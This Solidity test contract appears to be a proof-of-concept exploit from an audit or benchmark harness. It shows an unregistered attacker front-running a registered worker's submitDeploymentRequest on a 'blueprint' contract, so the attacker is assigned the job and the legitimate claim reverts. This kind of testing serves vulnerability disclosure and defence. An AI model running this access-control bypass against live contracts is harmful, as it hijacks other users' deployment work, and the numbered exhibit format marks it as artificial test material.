// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L01_r1 is ExhibitHarness {
    function _createDeploymentRequest(address user, bytes32 pid) private returns (bytes32 req) {
        vm.prank(user);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server");
    }

    function _claim(address who, bytes32 pid, bytes32 req) private returns (bool ok) {
        vm.prank(who);
        (ok,) = address(blueprint).call(
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req)
        );
    }

    function _claimData(bytes32 pid, bytes32 req) private pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address user = address(0xB0B);
        address worker = address(0x1234);
        address attacker = address(0xBAD);

        vm.prank(worker);
        blueprint.setWorkerPublicKey(hex"1234");
        assertEq(blueprint.getWorkerPublicKey(attacker).length, 0, "attacker must be unregistered");

        bytes32 pid1 = keccak256("project-1");
        bytes32 req1 = _createDeploymentRequest(user, pid1);

        vm.prank(worker);
        bool okBefore = _probe("workerClaim", address(blueprint), _claimData(pid1, req1));
        assertTrue(okBefore, "legitimate worker claim should succeed before attack");

        bytes32 pid2 = keccak256("project-2");
        bytes32 req2 = _createDeploymentRequest(user, pid2);

        bool attackerOk = _claim(attacker, pid2, req2);
        assertTrue(attackerOk, "unregistered attacker claim should succeed");

        (, address assigned) = blueprint.requestDeploymentStatus(req2);
        assertEq(assigned, attacker, "attacker should be assigned as worker");

        vm.prank(worker);
        bool okAfter = _probe("workerClaim", address(blueprint), _claimData(pid2, req2));
        assertFalse(okAfter, "legitimate worker claim should revert after attacker front-run");
    }
}
